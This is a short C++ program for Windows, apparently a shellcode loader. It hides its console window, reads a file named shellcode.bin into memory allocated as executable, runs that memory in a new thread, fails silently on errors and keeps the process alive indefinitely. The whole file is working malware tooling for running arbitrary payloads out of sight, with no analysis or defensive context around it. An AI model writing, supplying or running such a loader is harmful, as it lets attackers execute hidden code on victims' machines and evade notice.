#include <windows.h>
#include <iostream>
#include <fstream>

int main()
{
    // Hide the console window
    ::ShowWindow(::GetConsoleWindow(), SW_HIDE);

    // Open the shellcode file in binary mode
    std::ifstream file("shellcode.bin", std::ios::binary | std::ios::ate);
    if (!file)
    {
        return 1; // Silently fail
    }

    std::streamsize size = file.tellg();
    file.seekg(0, std::ios::beg);

    char* buffer = new char[size];
    if (!file.read(buffer, size))
    {
        delete[] buffer;
        return 1;
    }

    LPVOID execMem = VirtualAlloc(
        nullptr,
        size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (!execMem)
    {
        delete[] buffer;
        return 1;
    }

    memcpy(execMem, buffer, size);
    delete[] buffer;

    HANDLE hThread = CreateThread(
        nullptr,
        0,
        (LPTHREAD_START_ROUTINE)execMem,
        nullptr,
        0,
        nullptr
    );

    if (!hThread)
    {
        return 1;
    }

    // Keep the process alive
    while (true)
    {
        Sleep(5000);
    }

    return 0;
}
